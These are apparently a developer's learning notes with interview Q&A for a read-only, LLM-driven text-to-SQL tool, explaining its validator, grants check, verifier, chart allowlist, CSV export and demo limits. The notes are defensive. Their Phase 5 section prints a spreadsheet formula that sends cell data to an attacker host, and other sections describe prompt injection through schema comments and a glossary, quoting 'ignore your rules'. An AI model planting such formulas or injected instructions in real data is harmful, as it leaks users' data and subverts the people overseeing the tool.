# Learning notes and interview Q&A

## Phase 1: database, read-only user, schema reading

### What was built

- A sample online store database (customers, products, orders, payments, visits) with fixed data.
- A read-only MySQL user that can only SELECT and SHOW VIEW on that database.
- A Spring Boot app that, at startup, connects to MySQL, checks the user's grants, and reads the schema.
- Two endpoints: `/api/status` and `/api/schema`.
- Docker Compose that runs the app on 127.0.0.1 only, plus the optional sample database.

### Data flow at startup

1. Spring reads settings from `.env` into `DbSettings`.
2. `DataSourceConfig` builds a Hikari connection pool. Connections are marked read-only, use the
   chosen TLS mode, and have connect and socket timeouts.
3. `StartupCheck` opens one connection. If it fails, `ConnectionErrors` turns the driver error into a
   plain sentence, and the app stops.
4. `StartupCheck` runs `SHOW GRANTS FOR CURRENT_USER()`, `SELECT CURRENT_ROLE()` and
   `SELECT @@mandatory_roles`, and passes the text to `GrantsChecker`. Any problem stops the app.
5. `SchemaReader` reads tables, columns, keys and comments from `information_schema` into `SchemaInfo`.
6. The controller serves the status and schema as JSON. `HostOriginFilter` checks every request first.

### Interview Q&A

**Q: Why do you need a read-only database user if you also validate the SQL?**
Defence in depth. The validator (Phase 2) can have bugs, and the LLM can be tricked. If the database
user can't write, even a bug can't damage data. There are three layers: grants (MySQL refuses),
a read-only connection (the driver refuses), and the SQL validator (our code refuses).

**Q: How does the grants check work, and why an allowlist?**
It parses each `SHOW GRANTS` line with a regex. Only global `USAGE` (meaning no privileges) and
`SELECT` / `SHOW VIEW` on the configured database pass. Everything else, including roles, proxy
grants, `WITH GRANT OPTION` and lines it doesn't understand, is refused. A denylist would miss
privileges that new MySQL versions add; an allowlist fails safe.

**Q: Why refuse roles?**
`SHOW GRANTS FOR CURRENT_USER()` doesn't show the privileges inside a role, so we can't verify them.
Refusing roles keeps the check simple and honest.

**Q: Why is the GrantsChecker separate from the code that queries MySQL?**
It's a pure function: text in, problems out. That makes it easy to unit test with 31 cases without a
database. The integration test then runs it against real MySQL users (root, a writer, a FILE user,
a role user).

**Q: What do the TLS modes mean?**
`REQUIRED` encrypts but doesn't check who you're talking to, so a man-in-the-middle is possible.
`VERIFY_CA` checks the certificate is signed by a trusted CA. `VERIFY_IDENTITY` also checks the host
name matches the certificate. We default to `VERIFY_IDENTITY`; the sample database uses `REQUIRED`
because it runs on the same computer.

**Q: How do you support a custom CA certificate?**
Providers give a `.pem` file, but the MySQL driver wants a Java truststore. `TrustStoreBuilder` reads
the PEM with `CertificateFactory`, writes a temporary PKCS12 truststore with a random password, and
passes it to the driver. With a custom CA we also set `fallbackToSystemTrustStore=false`, so only that
CA is trusted. A test proves `VERIFY_CA` works with the CA and fails without it.

**Q: Why is the socket timeout longer than the query timeout?**
The query timeout asks MySQL to stop a slow query cleanly. The socket timeout is a last resort for a
dead network. If the socket timeout were shorter, it would cut the connection mid-query and the user
would get a confusing network error instead of "query took too long". It is calculated as query
timeout + 30 seconds, so it can't be set wrong.

**Q: The app binds to 0.0.0.0 in Docker. Isn't that unsafe?**
Inside a container, 0.0.0.0 means "all of the container's interfaces", which Docker needs to forward
traffic. The safety comes from the port mapping `127.0.0.1:8080:8080`: on the host, only the loopback
address is published, so other machines can't connect.

**Q: Why check Host and Origin headers when the app is only on localhost?**
Your browser can still be used against localhost. DNS rebinding points an attacker's domain at
127.0.0.1, so their page can call your API; the `Host` header then shows their domain and we reject it.
Another website calling the API sends its own `Origin`, which we also reject. There is no CORS config
at all, because the UI is served from the same origin.

**Q: Why read the schema from information_schema instead of JDBC DatabaseMetaData?**
Both work. `information_schema` gives table and column comments reliably in three simple queries, and
the SQL is easy to read. MySQL only shows rows for tables the user may access.

**Q: How do you make startup errors readable?**
`StartupCheck` throws `StartupFailedException` with a problem and an action. A Spring Boot
`FailureAnalyzer` (registered in `META-INF/spring.factories`) prints them as "Description" and
"Action" instead of a long stack trace.

**Q: How do you test against a real MySQL?**
Testcontainers starts `mysql:9.7` in Docker and runs the same `db/sample` init scripts as Docker
Compose. One container is shared by all integration tests. Unit tests run with `mvn test`; integration
tests (`*IT`) run with `mvn verify` through the Failsafe plugin.

**Q: Why is the sample data generated by a script but committed as SQL?**
The script uses a fixed random seed, so the output is always identical. Committing the SQL means users
don't need Python, and the Phase 6 evaluation can rely on exact expected results.

**Q: Why does the read-only user script use a .sh file instead of .sql?**
So the password comes from `SAMPLE_RO_PASSWORD` in `.env` instead of being written in git.

## Phase 2: question to validated SQL to result, basic UI

### What was built

- `POST /api/ask`: takes a question and streams live steps and the final result with Server-Sent Events.
- The **SQL Writer agent** (`SqlWriterAgent`): one Spring AI `ChatClient` call that returns a Java record
  (`SqlDraft`: the SQL plus plain-English assumptions) through structured output.
- The **SQL validator** (`SqlValidator`, `CommentScanner`, `SqlText`, `FunctionAllowlist`): rules 1 to 9.
- The **query runner** (`QueryRunner`): rule 10, two timeouts and a row limit.
- `TableSelector` and `SchemaPrompt`: which tables the model sees, written as compact text.
- `QuestionService`: runs the steps in order, with at most 2 retries.
- A React + Vite + Tailwind UI: connection status, question box, live steps, result table,
  "Show SQL and assumptions", clear errors. Spring Boot serves the built UI.

### Data flow for one question

1. The browser POSTs `{ "question": "..." }` to `/api/ask`. `HostOriginFilter` checks Host and Origin first.
2. `AskController` returns an `SseEmitter` and runs the work on a virtual thread.
3. `TableSelector` picks tables: the whole schema if small, otherwise tables matching the question's words
   plus their foreign-key neighbours. `SchemaPrompt` writes them as text (names, types, keys, comments).
4. `SqlWriterAgent` sends the system prompt (rules, allowed functions, "today") and the user prompt
   (`<schema>`, `<question>`) to Grok. Spring AI sends our record's JSON schema as `response_format`, so the
   model must reply as `{ sql, assumptions }`. No rows or sample data are ever in the prompt.
5. `SqlValidator` checks the SQL and prints it back from the syntax tree with a safe `LIMIT`.
6. `QueryRunner` runs it with `MAX_EXECUTION_TIME` and `setQueryTimeout`, and converts rows to JSON values.
7. If step 5 or 6 fails, the problem goes back to the SQL Writer as `<previous_attempts>` (MySQL errors are
   scrubbed first by `ErrorScrubber`). After 2 retries the user gets an honest failure message.
8. Each step is sent to the browser as an SSE `step` event; the end is a `result` or `failure` event.
   The browser shows the rows. They never go back to the LLM.

### Interview Q&A

**Q: Why validate the SQL in Java if the database user is read-only anyway?**
Defence in depth, and more than writes. A read-only user can still run `SLEEP(100)`, read
`information_schema`, lock rows with `FOR SHARE`, or run a query that scans billions of rows. The validator
blocks those before they reach MySQL, and gives the model a precise reason so it can fix its query.

**Q: Why parse SQL with JSqlParser instead of using regular expressions?**
SQL is nested: subqueries, CTEs, functions inside functions. A parser gives a syntax tree, so we can find
every table and every function wherever it is. Regex can't reliably tell a table name from a string or an
alias. We do keep two small text checks, for comments and as a safety net, because they're simple and they
work on the raw text before the parser drops anything.

**Q: Why reject all comments?**
MySQL runs code inside "executable comments" like `/*!50000 ... */`, and the parser treats them as plain
comments, so a check on the tree would miss them. Generated SQL never needs comments, so the simplest safe
rule is to reject `/*`, `--` and `#` anywhere outside quotes.

**Q: How do you avoid being fooled by quotes, like `'a -- b'`?**
`SqlText.maskQuoted` replaces the inside of every string and quoted name with spaces, handling doubled
quotes and backslash escapes like MySQL does. The comment, variable and function checks run on that masked
text, so text inside a string can't trigger them and can't hide anything either.

**Q: How does the function allowlist work, and why an allowlist?**
We extend JSqlParser's `TablesNamesFinder`, which already visits every node to collect tables, and override
`visit(Function)` and `visit(AnalyticExpression)` to check each name. A text-level safety net also checks
every `name(` in the masked SQL. An allowlist fails safe: `SLEEP`, `BENCHMARK`, `LOAD_FILE` and functions
added in future MySQL versions are rejected without us listing them. `WEEK`, `QUARTER`, `MONTHNAME`,
`TIMESTAMPDIFF` and other read-only date functions are allowed because business questions need them.

**Q: Why are NOW() and CURDATE() blocked?**
So answers are repeatable. The prompt says "Today is 2026-06-30" (from `QM_TODAY`, or the real date), and the
model writes date literals. The same question then gives the same SQL and the same rows, which also makes the
Phase 6 evaluation reliable.

**Q: How is the row limit enforced?**
Twice. The validator adds `LIMIT 1000` (or lowers a bigger limit) on the syntax tree, and the JDBC
`setMaxRows` stops the driver even if the limit were missing. The UI says when the limit was reached.

**Q: Why two query timeouts?**
`SET SESSION MAX_EXECUTION_TIME` makes MySQL stop the SELECT itself. `Statement.setQueryTimeout` makes the
driver cancel it if MySQL doesn't. The socket timeout is always 30 seconds longer than both, so a slow query
ends with "took longer than 15 seconds", not a confusing network error.

**Q: What is structured output and how do you use it?**
Instead of parsing free text, we give the model a JSON schema and it must answer in that shape. Spring AI
builds the schema from the `SqlDraft` record. With `useProviderStructuredOutput()` it is sent as the API's
`response_format: json_schema`; `validateSchema()` checks the reply against the schema and asks again (up to 3 times, Spring AI's default) if it doesn't match.
`QM_NATIVE_STRUCTURED_OUTPUT=false` falls back to putting the schema in the prompt.

**Q: How do you call Grok with Spring AI's OpenAI client?**
xAI's API is OpenAI-compatible. We set `spring.ai.openai.base-url=https://api.x.ai/v1` and the key from `.env`.
Spring AI 2.1 uses the official OpenAI Java SDK, which appends `/chat/completions`. A test with a fake server
proves the exact path, model name and `json_schema` in the request.

**Q: How do retries work, and why only two?**
If validation or execution fails, the SQL and the problem go back to the SQL Writer as `<previous_attempts>`.
Models usually fix a wrong column name on the first retry. More retries cost money and time and rarely help,
so after 2 we stop and say so honestly. If the AI call itself fails (bad key, no internet), we don't retry.

**Q: A MySQL error goes back to the LLM. Couldn't it contain data?**
It could, in quotes, for example "Truncated incorrect DOUBLE value: 'someone@example.com'". `ErrorScrubber`
keeps a quoted part only if it is a table or column name, a MySQL clause name, or text the model wrote in its
own SQL. Anything else becomes `'?'`.

**Q: How do you stop prompt injection through schema comments or the question?**
Comments and questions are data inside `<schema>` and `<question>` blocks, and the system prompt says text in
them can't change the rules. Comments are flattened to one line; tag-like text that could close a block is
removed. But the real protection is that safety doesn't depend on the prompt: even if the model is tricked,
the validator, read-only user and timeouts still apply.

**Q: Why send only some tables for big schemas?**
Prompts cost money per token and very long schemas confuse models. Small schemas (40 tables, 12,000
characters by default) go whole, which gives the best answers. Bigger ones use a simple keyword match plus
foreign-key neighbours: easy to explain, predictable, and no embeddings or vector database needed.

**Q: Why Server-Sent Events and not WebSockets?**
The data only flows one way, server to browser, for one request. SSE is plain HTTP, works with Spring MVC's
`SseEmitter`, and needs no extra protocol. Because the question goes in a POST body, the browser reads the
stream with `fetch` and a small parser (`sse.js`) instead of `EventSource`, which only does GET.

**Q: How is the UI served?**
`npm run build` writes the React files into Spring Boot's `static` folder, so one app serves both on
127.0.0.1:8080. Same origin means no CORS configuration at all. In development, Vite's proxy forwards `/api`.

**Q: How do you test the LLM part without paying for API calls?**
`FakeLlmServer` is a tiny HTTP server that speaks the OpenAI Chat Completions format. `AskIT` starts the real
app against it and the real MySQL container, and checks the request path, the JSON schema, retries, the
"give up after 2 retries" rule, and that no row data appears in any LLM request. `LiveLlmIT` makes real calls
and runs only when an API key is available.

## Phase 3: clarification and Verifier

### What was built

- The SQL Writer now returns a `WriterAnswer`: either `kind = SQL` (query + assumptions) or
  `kind = CLARIFY` (a question + 2 to 4 options, each naming the tables/columns it needs).
- `ClarificationCheck`: Java checks a clarifying question before the user sees it.
- The **Verifier agent** (`VerifierAgent`): a second model call that reviews the validated SQL against the
  question (joins, filters, date ranges, double counting) and returns a `Verdict { ok, problems }`.
- `/api/ask` accepts `clarifications: [{ question, answer }]`; a new SSE event `clarification`.
- UI: `ClarifyButtons` shows the question, one button per option and a free-text box.

### Data flow with a clarification

1. "Who are our best customers?" goes to the SQL Writer as before.
2. The writer sees that "best" could mean most revenue or most orders and returns `kind = CLARIFY`.
3. `ClarificationCheck` makes sure there are 2 to 4 options, each with a label and a meaning, and that every
   table or column an option `uses` exists. If not, it counts as a failed attempt and the writer tries again.
4. The server sends a `clarification` event and ends the stream. Nothing ran against the database.
5. The user clicks "Most orders" (or types). The browser POSTs the same question again with
   `clarifications: [{ question: "What makes a customer the best?", answer: "Most orders: ..." }]`.
6. The writer's prompt now has a `<clarifications>` block ("The user has answered"), so it writes SQL.
7. Validation (Java) → **Verifier** (AI) → run. A verifier problem goes back to the writer like any other
   failure, and counts towards the 2 retries.
8. After 2 clarification rounds, if the writer still wants to ask, the user is told to rephrase. It never guesses.

### Interview Q&A

**Q: Why ask a clarifying question instead of guessing?**
A wrong answer that looks right is worse than no answer. "Best customers" by revenue and by number of orders
can be completely different people. The rule is: ask only when different readings change the answer, and
otherwise state the choice as an assumption the user can see under "Show SQL and assumptions".

**Q: How do you stop the model from offering options the data can't support?**
Each option has a `uses` list of tables or `table.column` names. `ClarificationCheck` looks every one up in
the schema read at startup. An option that uses `orders.profit_margin`, which doesn't exist, is rejected and
the writer has to try again. The check also enforces 2 to 4 options with a label and a meaning.

**Q: Why is the clarification flow stateless?**
The server doesn't remember anything between requests. The browser sends the original question and every
answer so far each time. That means no session storage, no cleanup, nothing lost on restart, and each request
can be tested on its own (see `AskIT.theAnswerComesBackInTheNextRequest`).

**Q: Why at most two clarification rounds?**
If two answers didn't make the question clear, a third rarely will, and endless questions are annoying. We
stop and ask the user to rephrase with the measure, period or status they mean.

**Q: Why a separate Verifier agent? Isn't the writer already careful?**
Writing and reviewing are different tasks. The verifier sees the finished SQL next to the question and looks
only for logical mistakes: a missing filter, a wrong date boundary, a join that multiplies rows before `SUM`.
These are exactly the errors that run without any SQL error and silently give a wrong number. It runs after
the Java validator (no point reviewing unsafe SQL) and before execution (so a wrong query never runs).

**Q: What is double counting, with an example from this database?**
An order can have several payments (a failed attempt, then a success). If you join `orders` to `payments` and
then `SUM(o.quantity * o.unit_price)`, an order with two payment rows is counted twice. The fix is to aggregate
payments per order first, or filter to one payment per order. Both the writer prompt and the verifier prompt
mention it.

**Q: The verifier is also an LLM. Can it be wrong?**
Yes. It can miss a problem or complain about a correct query. That's why safety never depends on it: the Java
validator, read-only user and timeouts do. The verifier only improves correctness, and its complaints go back
to the writer with the retry limit, so a wrong complaint costs at most one retry. The evaluation in Phase 6
measures the real accuracy of the whole pipeline.

**Q: Why use the same model for writer and verifier?**
Both need strong SQL reasoning, and grok-4.7 is configured for both (`QM_SQL_MODEL`). The prompts and the task
differ: the writer creates, the verifier reviews with a checklist. The model name is a setting, so you could
use a different model for either.

**Q: How do the agents share code?**
`LlmCall.entity(...)` is the one place that calls the model: system text and user text in, a Java record out,
with native structured output and schema validation. Each agent is a small class that builds its prompt and
calls it. No agent framework.

## Phase 4: charts

### What was built

- `ChartAgent` (grok-4.3, `QM_CHART_MODEL`) returns `ChartAnswer`: `CHART` with a Vega-Lite spec, `NUMBER`, or
  `TABLE`, plus a short reason.
- `ChartSpecValidator` checks the spec in Java with allowlists: only `mark`, `encoding`, `title`,
  `description`; known marks, channels, types, aggregates and time units; every `field` must be a result
  column; no URL anywhere; no `data`, `transform`, `params`, `config`, expressions, `href`, `url` or images.
- `QuestionService.chooseChart` skips the model for 0 rows (table) and a single value (big number), gives the
  model two tries, and falls back to the table if both specs fail the check.
- The UI adds the rows to the spec in the browser (`chart.js`), draws it with vega-embed using a loader that
  refuses every file or URL, and shows "Show chart spec".

### Data flow for the chart

1. The query has run and the table is already on screen (the `result` event).
2. Java sends the Chart Agent only the question, column names with their kinds (`city (TEXT)`), and the row
   count. No values.
3. The agent returns a spec as text. Java parses it and checks it against the allowlists. If it fails, the
   problem goes back for one more try; after that we show only the table.
4. The `chart` event carries the checked spec. The browser builds `data.values` from the rows it already has and
   draws the chart.

### Interview Q&A

**Q: How can the model design a chart without seeing the data?**
A chart choice mostly depends on the shape of the result: which columns are categories, numbers or dates,
and how many rows there are. "5 rows of city + revenue" is a bar chart; "12 months + count" is a line. That is
enough, so we keep the promise that result rows never go to the LLM.

**Q: Why validate a chart spec? It's just JSON for a picture.**
Vega-Lite is powerful. A spec can load data from a URL (`data.url`), run expressions (`calculate`,
`labelExpr`, `params`), add links (`href`) or show images from the web. A spec with `data.url` pointing at an
attacker's server could leak information through the request, and expressions are code. The model's output is
untrusted, and prompt injection through a schema comment could try to sneak these in. So we allow only a small,
known-safe subset, and the browser loader refuses all loading as a second lock.

**Q: Why an allowlist and not a blocklist?**
Vega-Lite has hundreds of options and adds more over time. A blocklist would need to know every dangerous one
forever. An allowlist only accepts what we understand, and anything new is rejected by default. The cost is
that some fancy charts are refused, which is fine for this tool.

**Q: Why decide "single number" and "no rows" in Java instead of asking the model?**
They are certain from the shape alone, so a model call would cost time and money and could only be wrong.

**Q: Why are the rows added in the browser and not on the server?**
The browser already has the rows from the `result` event. Adding them on the server would send the data twice.
It also makes the separation clear: the server sends a checked recipe, the browser cooks it with local data.

**Q: What if the chart can't be drawn?**
The table is always shown first, so the answer is never lost. A spec that fails the check falls back to the table
with a reason; a drawing error in the browser is shown in place of the chart.

## Phase 5: history, CSV export, glossary

### What was built

- **History**: `HistoryStore` saves each question in an H2 database file (`data/history.mv.db`, set by
  `QM_HISTORY_DIR`). `HistoryRecorder` sits between the question service and the browser: it passes every event
  on and saves one entry when the question ends (answered, needs a clarification, or failed).
  `GET /api/history` returns the last 50. The UI lists them with an "Ask again" button. Result rows are never
  saved, only the question, clarifications, SQL, assumptions, row count and outcome.
- **CSV export**: made in the browser from the rows on screen (`csv.js`). Text cells that start with
  `= + - @`, a tab or a carriage return get a `'` in front, so a spreadsheet won't run them as formulas.
- **Glossary**: an optional text file (`QM_GLOSSARY_FILE`, default `glossary.txt`) with lines like
  `revenue: ...`. It's read once at startup with limits (100 terms, 500 characters each, 20 KB file) and sent
  to the SQL Writer and Verifier in a `<glossary>` block. Terms used in the question also help pick tables.
  `GET /api/glossary` shows the terms in the UI.

### Data flow

1. Startup: the glossary file is read and checked. A mistake stops startup with the line number.
2. A question comes in. If it says "revenue", the definition's words (orders, quantity...) help choose tables.
3. The writer and verifier see `<glossary>` next to `<schema>`, both marked as data, not instructions.
4. When the answer (or failure, or clarifying question) is sent, the recorder writes one row to H2.
5. The browser reloads `/api/history`. "Ask again" sends the saved question and clarifications again.
6. "Download CSV" turns the rows already in the browser into a file. Nothing goes to the server.

### Interview Q&A

**Q: Why H2 for history and not the user's MySQL?**
Our MySQL user is read-only on purpose, and we refuse to start if it can write. History needs writes, so it
lives in a separate, local, embedded database: no server to install, one file, easy to delete. It's also not a
Spring `DataSource` bean, so no other code can accidentally use it instead of MySQL.

**Q: Why not save the result rows in history?**
Privacy and freshness. The rows are the user's business data; keeping copies in another file is a new place
for them to leak. And data changes, so "Ask again" should run the query again rather than show old numbers.

**Q: What is CSV formula injection?**
Spreadsheet apps run a cell that starts with `=`, `+`, `-` or `@` as a formula. If a customer's name in the
database is `=HYPERLINK("http://evil.example?"&A1, "Click")`, opening the exported CSV could send data to an
attacker or worse. We prefix such text cells with `'` (the OWASP recommendation), which shows them as plain
text. Real numbers like `-5` are left alone because they are numbers, not text.

**Q: Why build the CSV in the browser?**
The browser already has the rows. A server endpoint would have to run the query again or keep the rows in
memory. Building it in the browser is simpler and the data doesn't travel again.

**Q: Could someone use the glossary for prompt injection?**
They could write "ignore your rules" in it, but it doesn't matter for safety: the glossary is put in a
`<glossary>` block that the system prompt calls data, tags inside it are removed, and above all, every safety
rule is enforced in Java (validator, read-only user, timeouts). The worst a bad glossary can do is make
answers wrong, which is why the user owns and controls the file.

**Q: Why does the whole glossary go to the model, but not the whole schema?**
The glossary is small by design (at most 100 short terms), and a term in the definition of another term may
matter. A big schema can be thousands of columns, so there we pick the relevant tables.

**Q: What happens if saving history fails?**
The recorder catches and logs the error. The user still gets the answer: history is a convenience, not part of
answering.

## Phase 6: evaluation, README, license

### What was built

- `eval/questions.yml`: 30 questions about the sample database. 22 are clear; 8 are ambiguous ("best
  customers", "top product", "best month"...) and come with the answer a user would type when asked.
  Each question has a hand-written reference SQL and the expected rows.
- `EvalReferenceIT` (no LLM): every reference query passes our validator, runs as the read-only user, and gives
  exactly the expected rows. So the expected answers are proven, not typed in by hand.
- `ResultMatcher`: compares result rows, not SQL text. Row order, column names and extra columns don't
  matter; numbers may differ by 0.01.
- `EvalIT` (real model, opt-in with `-Dqm.eval=true`): asks each question through the real `QuestionService`,
  answers clarifying questions with the text from the file, and writes `eval/report.md` with accuracy for
  clear and ambiguous questions, each failure, and the SQL.
- README with beginner setup, how to connect your own database, privacy note, security, limitations. MIT license.

### Data flow of the evaluation

1. Load the 30 cases from the YAML file.
2. For each case, call `QuestionService.ask` directly (no HTTP) and collect the events.
3. Clear question: a clarifying question counts as a miss; otherwise compare the rows.
4. Ambiguous question: no clarifying question means the model guessed, a miss. Otherwise send our answer as a
   clarification and compare the rows of the final result.
5. Write the summary and per-question table to `eval/report.md`.

### Interview Q&A

**Q: Why compare results instead of SQL text?**
The same answer can be written in many ways: `JOIN` or subquery, `COUNT(*)` or `COUNT(id)`, different aliases.
Comparing text would mark correct queries as wrong. What the user cares about is the numbers, so we run the
query and compare rows. This is called execution accuracy.

**Q: Why allow extra columns and any row order?**
"Top 3 products by revenue" can correctly return product names only, or names plus revenue, in any order of
columns. The matcher tries to find the expected columns among the answer's columns. Row order is ignored
because the question usually doesn't ask for one; "top 3" is still checked because the set of rows must
match exactly, with no extra rows.

**Q: How do you know the expected answers are right?**
They're the output of reference queries I wrote and reviewed, and `EvalReferenceIT` reruns those queries on
every build. If the sample data or a query changes, that test fails before any accuracy number is reported.
For "top N" questions I picked N so there are no ties, otherwise two answers could both be correct.

**Q: How do you evaluate ambiguous questions?**
Two parts: the model must ask (guessing is wrong, because the project's rule is "never guess when the meaning
changes the answer"), and after we answer like a user would, the result must be correct. The report counts
both "guessed instead of asking" and "asked when not needed", because both are real failure modes.

**Q: Why isn't the evaluation part of the normal test run?**
It calls a paid API, takes minutes, and its result varies between runs because the model isn't
deterministic. Normal tests must be free, fast and repeatable, so they use a fake model. The evaluation is a
measurement you run on purpose.

**Q: What are the limits of 30 questions?**
It's a small, single-database sample, so the accuracy number has a wide error margin (one question is more than
3 percentage points). It's good for catching regressions when you change a prompt, not for claiming a
general accuracy. A bigger, more varied set would be the next step.

**Q: Why MIT?**
It's short and permissive: anyone can use, change and share the code, including commercially, as long as the
license text stays. That suits a small open-source tool meant to be learned from.

## Public demo deployment (TiDB Cloud + Render + Vercel)

### What was built

- `QM_DEMO_MODE`: 10 questions per visitor per 24 hours (counted per IP address and per browser id),
  200 for everyone together, no shared history, database host and user hidden. Off on your own computer.
- `DemoLimiter`: in-memory counters with a 24-hour window. `Visitor` reads the IP (from
  `CF-Connecting-IP` on Render) and the browser's random id (`X-QM-Device` header).
- `HostOriginFilter` now also accepts an exact list of other sites (`QM_ALLOWED_ORIGINS`) and answers
  their CORS preflight. Still no wildcard.
- The UI reads `VITE_API_BASE_URL` at build time, so it can live on Vercel while the API is on Render.
- `render.yaml` (Render Blueprint), `frontend/vercel.json`, `docs/DEPLOY.md`.
- TiDB support, found by testing against TiDB in Docker: `DB_READ_ONLY_SESSION=false` (TiDB refuses
  `SET SESSION TRANSACTION READ ONLY`) and a missing `@@mandatory_roles` counts as "no mandatory roles".

### Data flow in demo mode

1. The browser on Vercel sends `POST https://api.../api/ask` with its `Origin` and `X-QM-Device` headers.
   Because it is another site with a custom header, the browser first sends an `OPTIONS` preflight.
2. `HostOriginFilter` checks the Host and that the Origin is in the allowed list, then answers the preflight
   (or adds `Access-Control-Allow-Origin` to the real answer).
3. `AskController` asks `DemoLimiter` if this IP and browser still have questions. If not: HTTP 429 with a
   clear message. If yes: the normal flow runs, but nothing is written to history.

### Interview Q&A

**Q: Why count by IP and by browser id, and why also a daily total?**
IP alone blocks a whole office or college behind one address too early, and can be changed with a VPN. A
browser id alone is reset by clearing site data. Using both makes casual abuse harder. Neither is
unbreakable, so the daily total is the real guarantee: one day can never cost more than about 200
questions, whatever someone does.

**Q: Why not trust `X-Forwarded-For`?**
On Render the visitor can send their own `X-Forwarded-For` and the proxy only appends to it, so the first
entry can be faked. Render's network (Cloudflare) overwrites `CF-Connecting-IP`, so that header is the one
to trust there. The header name is a setting, empty by default (use the connection address).

**Q: What is a CORS preflight and why do we answer it ourselves?**
Before a cross-site request with JSON or a custom header, the browser sends `OPTIONS` asking "may this site
call you with these methods and headers?". The server must answer with `Access-Control-Allow-*` headers.
We answer it in the same filter that checks Host and Origin, so all the "who may call us" rules are in one
small class. We echo back only an exact allowed origin, never `*`.

**Q: Why keep counts in memory instead of a database?**
It is a demo, the counts only need to last a day, and the free Render plan has no persistent disk. A
restart resets the counts, which is acceptable because the provider's spending limit stays as a hard stop.
For a real product you would use Redis or a database and add login.

**Q: How did you find the TiDB problems?**
By running the real Docker image against TiDB in Docker instead of assuming "MySQL compatible" means
identical. Startup failed twice with clear messages (`READ ONLY has only noop implementation`, `Unknown
system variable 'mandatory_roles'`), and both fixes are small and explained in code comments.
